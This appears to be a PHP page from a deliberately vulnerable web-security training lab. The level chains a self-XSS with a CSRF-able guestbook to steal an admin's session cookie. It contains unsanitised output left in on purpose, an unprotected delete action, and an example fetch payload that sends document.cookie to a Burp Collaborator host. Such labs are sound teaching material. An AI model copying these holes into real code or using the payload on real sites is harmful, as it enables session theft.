<?php
session_start();
 $comments_file = 'comments.json';

// Load comments from the "database"
 $comments = json_decode(file_get_contents($comments_file), true);

// Handle comment submission
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['comment'])) {
    // VULNERABILITY 1 (Stored XSS): Comment is saved without sanitization.
    $new_comment = [
        'author' => 'User',
        'text' => $_POST['comment'],
        'ip' => $_SERVER['REMOTE_ADDR']
    ];
    $comments[] = $new_comment;
    file_put_contents($comments_file, json_encode($comments));
    header('Location: level9.php?status=success');
    exit();
}

// Handle admin action (e.g., delete comment)
// VULNERABILITY 2 (CSRF): This action is not protected by an anti-CSRF token.
if (isset($_GET['action']) && $_GET['action'] === 'delete' && isset($_GET['id'])) {
    // In a real app, there would be an admin check here. Assume the user IS an admin.
    unset($comments[$_GET['id']]);
    file_put_contents($comments_file, json_encode($comments));
    header('Location: level9.php?status=deleted');
    exit();
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Level 9: Chaining Self-XSS and CSRF</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="container">
        <a href="index.php" class="back-link">&larr; Back to Levels</a>
        <h1>Level 9: Chaining Self-XSS and CSRF</h1>
        <p><strong>Scenario:</strong> You have discovered a Self-XSS in your profile page. The admin of this site frequently views the guestbook. Your goal is to steal the admin's session cookie.</p>
        <p><strong>Steps:</strong></p>
        <ol>
            <li>Find the Self-XSS on the profile page (<a href="?page=profile">Click here for profile</a>).</li>
            <li>Create a payload that steals the cookie and sends it to a server you control (e.g., <code>fetch('https://your-collaborator-id.burpcollaborator.net?c='+document.cookie)</code>).</li>
            <li>Create a CSRF exploit link that forces the admin to submit a comment containing your XSS payload.</li>
            <li>When the admin views the guestbook, your payload will execute in their browser.</li>
        </ol>
        
        <hr>
        <h3>Guestbook</h3>
        <?php if (isset($_GET['status'])) echo "<p style='color:green;'>Action successful!</p>"; ?>

        <form method="POST" action="">
            <textarea name="comment" placeholder="Leave a comment..."></textarea>
            <input type="submit" value="Submit Comment">
        </form>

        <?php foreach ($comments as $id => $comment): ?>
            <div class="comment">
                <strong><?= htmlspecialchars($comment['author']) ?></strong> (<?= htmlspecialchars($comment['ip']) ?>)
                <p><?= $comment['text'] ?></p> <!-- VULNERABILITY: Stored XSS -->
                <a href="?action=delete&id=<?= $id ?>">[Delete]</a> <!-- VULNERABILITY: CSRF -->
            </div>
        <?php endforeach; ?>
    </div>
</body>
</html>

<?php
// Simple router for the profile page
if (isset($_GET['page']) && $_GET['page'] === 'profile') {
    ?>
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <title>User Profile</title>
        <link rel="stylesheet" href="style.css">
    </head>
    <body>
        <div class="container">
            <a href="level9.php" class="back-link">&larr; Back to Level 9</a>
            <h1>User Profile</h1>
            <p>Update your "About Me" section.</p>
            
            <form method="POST" action="level9.php">
                <input type="hidden" name="comment" value="">
                <label for="about_me">About Me:</label>
                <!-- VULNERABILITY (Self-XSS): Input is reflected back to the user on this page only. -->
                <input type="text" id="about_me" name="about_me" value="<?= isset($_POST['about_me']) ? $_POST['about_me'] : '' ?>">
                <input type="submit" value="Update Profile">
            </form>
            <?php
            if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['about_me'])) {
                // This is the self-XSS sink. It only affects the user who submitted it.
                echo "<h3>Profile Updated!</h3>";
                echo "<p>Your 'About Me' is now: " . $_POST['about_me'] . "</p>";
            }
            ?>
        </div>
    </body>
    </html>
    <?php
    exit();
}
?>
